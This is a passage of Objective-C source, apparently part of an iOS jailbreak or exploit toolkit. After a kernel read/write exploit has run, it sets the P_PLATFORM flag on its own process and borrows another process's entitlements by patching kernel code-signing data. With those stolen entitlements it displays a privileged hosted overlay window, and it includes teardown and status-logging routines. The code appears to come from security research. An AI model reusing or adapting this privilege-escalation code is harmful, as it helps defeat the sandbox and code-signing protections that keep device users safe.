                [invocation setArgument:&contextID atIndex:2];
                [invocation invoke];
                invoked = YES;
            }
        }
        KREHostedEmit(gKREHostedLogger,
            @"unregisterWindowWithContextID:%u responds=%d invoked=%d",
            gKREHostedContextID, responds ? 1 : 0, invoked ? 1 : 0);
    } else {
        KREHostedEmit(gKREHostedLogger,
            @"no hosted context to unregister (controller=%p contextId=%u)",
            (__bridge void *)gKREHostingController, gKREHostedContextID);
    }
    if (gKREHostedWindow) {
        gKREHostedWindow.hidden = YES;
    }
    if (gKREHostedPanel && gKREHostedTapRecognizer) {
        [gKREHostedPanel removeGestureRecognizer:gKREHostedTapRecognizer];
    }
    gKREHostingController = nil;
    gKREHostedWindow = nil;
    gKREHostedLabel = nil;
    gKREHostedPanel = nil;
    gKREHostedTapRecognizer = nil;
    gKREHostedVisible = NO;
    gKREHostedContextID = 0;
    KREHostedEmit(gKREHostedLogger, @"hosted window stopped");
}

void KREHostedOverlayStop(void) {
    KREHostedStopOnMain();
}

void KREHostedOverlaySetInteractive(BOOL interactive) {
    if (!NSThread.isMainThread) {
        dispatch_sync(dispatch_get_main_queue(), ^{
            KREHostedOverlaySetInteractive(interactive);
        });
        return;
    }
    gKREHostedInteractive = interactive ? YES : NO;
    if (gKREHostedPanel) {
        gKREHostedPanel.userInteractionEnabled = gKREHostedInteractive;
    }
    if (gKREHostedWindow && gKREHostedWindow.rootViewController) {
        gKREHostedWindow.rootViewController.view.userInteractionEnabled =
            gKREHostedInteractive;
    }
    KREHostedEmit(gKREHostedLogger,
        @"interactive=%@ (_ignoresHitTest=%@; applies to new registrations/touches)",
        gKREHostedInteractive ? @"YES" : @"NO",
        gKREHostedInteractive ? @"NO" : @"YES");
}

NSDictionary<NSString *, id> *KREHostedOverlayStatus(void) {
    int rc = 0, err = 0;
    NSString *xml = KREHOCSOPSEntitlementsXML(getpid(), &rc, &err);
    return @{
        @"entitlements_patched": @(gKREHOEntitlementsPatched),
        @"donor": gKREHODonorName ?: @"",
        @"donor_pid": gKREHODonorPID ?: @0,
        @"donor_keys": gKREHODonorKeySummary ?: @"",
        @"self_H": gKREHOSelfH.canonical ?
            KREHOHex(gKREHOSelfH.canonical) : @"",
        @"fake_readonly_alias": gKREHOFakeReadOnlyAlias ?
            KREHOHex(gKREHOFakeReadOnlyAlias) : @"",
        @"platform_granted": @(gKREHOPlatformGranted),
        @"hosted_visible": @(gKREHostedVisible),
        @"hosted_window": gKREHostedWindow ?
            [NSString stringWithFormat:@"%p", (__bridge void *)gKREHostedWindow] : @"",
        @"hosted_context_id": @(gKREHostedContextID),
        @"hosted_window_level": @(gKREHostedLevel),
        @"hosted_ticks": @(gKREHostedTicks),
        @"hosted_taps": @(gKREHostedTaps),
        @"interactive": @(gKREHostedInteractive),
        @"log_path": KREHostedLogPath(),
        @"csops_rc": @(rc),
        @"csops_errno": @(err),
        @"csops_has_hosting_key":
            @([xml containsString:KREHOWindowHostingEntitlement]),
        @"csops_xml": xml ?: @"",
    };
}

void KREHostedOverlayShutdown(void) {
    // Hide/unregister the window while the borrowed entitlement is still in
    // place, then restore H+0x10 and unmap the fake page.
    KREHostedStopOnMain();
    if (gKREHOEntitlementsPatched) {
        KRERestoreEntitlements(gKREHostedLogger, NULL);
    }
    gKREHostedLogger = nil;
}

void KREHostedEmergencyTeardown(NSString *reason) {
    NSString *text = reason.length ? reason : @"(no reason)";
    // Use the fsync log directly so this path never takes the shared
    // KRELogWrite lock while an exception is unwinding.
    KREHostedAppendLogLineQuiet([NSString stringWithFormat:
        @"[hosted] !!! emergency teardown: %@", text]);
    if (!krw_is_ready()) {
        KREHostedAppendLogLineQuiet(
            @"[hosted] emergency teardown: KRW not ready; carrier socket not active");
        return;
    }
    int status = krw_deinit();
    KREHostedAppendLogLineQuiet([NSString stringWithFormat:
        @"[hosted] emergency teardown: krw_deinit status=%d error=%@",
        status, krw_last_error() ?: @""]);
}

// ---------------------------------------------------------------------------
// Full test orchestration (background caller, main-thread UI registration)
// ---------------------------------------------------------------------------

NSDictionary<NSString *, id> *KREHostedOverlayTest(BOOL borrowEntitlements,
                                                   NSString *donorName,
                                                   BOOL grantPlatform,
                                                   KRELogBlock log,
                                                   NSString **error) {
    if (error) *error = nil;
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; run the exploit first";
        if (error) *error = message;
        KREHostedEmit(log, @"hosted overlay refused: %@", message);
        return nil;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        NSString *message = @"Duo layout is not resolved; run Exploit first";
        if (error) *error = message;
        KREHostedEmit(log, @"hosted overlay refused: %@", message);
        return nil;
    }
    KREHostedEmit(log,
        @"=== Hosted overlay test begin (pid=%d borrow=%d donor=%@ grant_platform=%d interactive=%d log=%@) ===",
        getpid(), borrowEntitlements ? 1 : 0,
        donorName.length ? donorName : @"(auto)", grantPlatform ? 1 : 0,
        gKREHostedInteractive ? 1 : 0, KREHostedLogPath());

    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (grantPlatform) {
        NSString *platformError = nil;
        BOOL granted = KREGrantPlatformToSelf(log, &platformError);
        if (granted) gKREHOPlatformGranted = YES;
        result[@"platform_granted"] = @(granted);
        KREHostedEmit(log, @"P_PLATFORM grant: %@%@",
            granted ? @"OK (p_flag P_PLATFORM set)" : @"FAILED",
            granted ? @"" : [NSString stringWithFormat:@" (%@)",
                platformError ?: @"unknown"]);
    } else {
        result[@"platform_granted"] = @NO;
        result[@"platform_already_granted"] = @(gKREHOPlatformGranted);
        KREHostedEmit(log, @"P_PLATFORM grant skipped (already_granted=%d)",
                      gKREHOPlatformGranted ? 1 : 0);
    }

    BOOL borrowOK = YES;
    NSString *borrowError = nil;
    if (borrowEntitlements) {
        if (gKREHOEntitlementsPatched) {
            KREHostedEmit(log,
                @"entitlements already borrowed from %@ pid=%@; reusing existing redirect",
                gKREHODonorName ?: @"?", gKREHODonorPID ?: @0);
            result[@"borrow_reused"] = @YES;
        } else {
            NSDictionary *borrow = KREBorrowEntitlements(donorName, log,
                                                         &borrowError);
            if ([borrow isKindOfClass:NSDictionary.class]) {
                result[@"borrow"] = borrow;
                borrowOK = [borrow[@"success"] boolValue];
            } else {
                borrowOK = NO;
            }
            if (!borrow || !borrowOK) {
                KREHostedEmit(log, @"entitlement borrow failed: %@",
                              borrowError ?: @"unknown");
            }
        }
    } else {
        KREHostedEmit(log,
            @"entitlement borrow skipped by request; current_patched=%d",
            gKREHOEntitlementsPatched ? 1 : 0);
        result[@"entitlements_patched_before_test"] =
            @(gKREHOEntitlementsPatched);
    }

    NSString *showError = nil;
    BOOL shown = KREHostedShowOnMain(log, &showError);
    result[@"window_shown"] = @(shown);
    result[@"window_context_id"] = @(gKREHostedContextID);
    result[@"window_level"] = @(gKREHostedLevel);
    result[@"interactive"] = @(gKREHostedInteractive);
    result[@"log_path"] = KREHostedLogPath();
    if (showError) result[@"window_error"] = showError;
    if (!shown) {
        KREHostedEmit(log, @"hosted window failed: %@",
                      showError ?: @"unknown");
        if (error) *error = showError ?: @"hosted window failed";
    }

    int rc = 0, err = 0;
    NSString *xml = KREHOCSOPSEntitlementsXML(getpid(), &rc, &err);
    result[@"csops_rc"] = @(rc);
    result[@"csops_errno"] = @(err);
    result[@"csops_has_hosting_key"] =
        @([xml containsString:KREHOWindowHostingEntitlement]);
    result[@"csops_xml_after"] = xml ?: @"";
    result[@"entitlements_patched"] = @(gKREHOEntitlementsPatched);
    result[@"success"] = @(shown &&
        (borrowOK || !borrowEntitlements || gKREHOEntitlementsPatched));
    result[@"borrow_ok"] = @(borrowOK);
    if (borrowError) result[@"borrow_error"] = borrowError;
    KREHostedEmit(log,
        @"=== Hosted overlay test end: shown=%d borrowOK=%d patched=%d contextId=%u csopsKey=%d log=%@ ===",
        shown ? 1 : 0, borrowOK ? 1 : 0,
        gKREHOEntitlementsPatched ? 1 : 0, gKREHostedContextID,
        [result[@"csops_has_hosting_key"] boolValue] ? 1 : 0,
        KREHostedLogPath());
    return result;
}
